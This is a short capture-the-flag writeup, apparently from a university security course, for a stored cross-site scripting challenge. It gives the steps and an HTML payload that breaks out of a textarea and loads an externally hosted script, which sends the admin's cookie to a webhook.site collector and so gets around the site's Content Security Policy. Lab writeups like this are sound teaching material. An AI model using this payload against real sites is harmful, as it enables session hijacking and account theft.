# Challenge `Read my lips: No more scripts!` writeup

- Vulnerability: Cross-Site Scripting (XSS)
- Where: `/posts_under_review` endpoint
- Impact: Allows an attacker to steal cookies by injecting malicious JavaScript code
- NOTE: This attack is just like the previous one. Using webhook instead of a nexus machine. No need to use the `/?search=` endpoint in the URL. Hide in a textarea tag. But due to the Content Security Policy, the attack is inside a javascript file hosted on the sigma server. The script simply calls the javasscript file.

## Steps to reproduce

1. create webhook on webhook.site
2. get the webhook url
3. Create a javascript file `Read_my_lips_No_more_scripts!_poc.js` with the *fetch* function
4. Use Filezilla to upload the file to the my personal sigma server in folder `/web`
5. Insert a random title and content in the blogpost form. Click *Create Post*
6. Insert the following html code in the *Content* field
```html
</textarea><script src="http://web.tecnico.ulisboa.pt/ist1102503/Read_my_lips_No_more_scripts!_poc.js"></script>
```
7. Click *Update post and send it for admin review*
8. The cookie will be displayed in the webhook site

[(POC)](Read_my_lips_No_more_scripts!_poc.js)
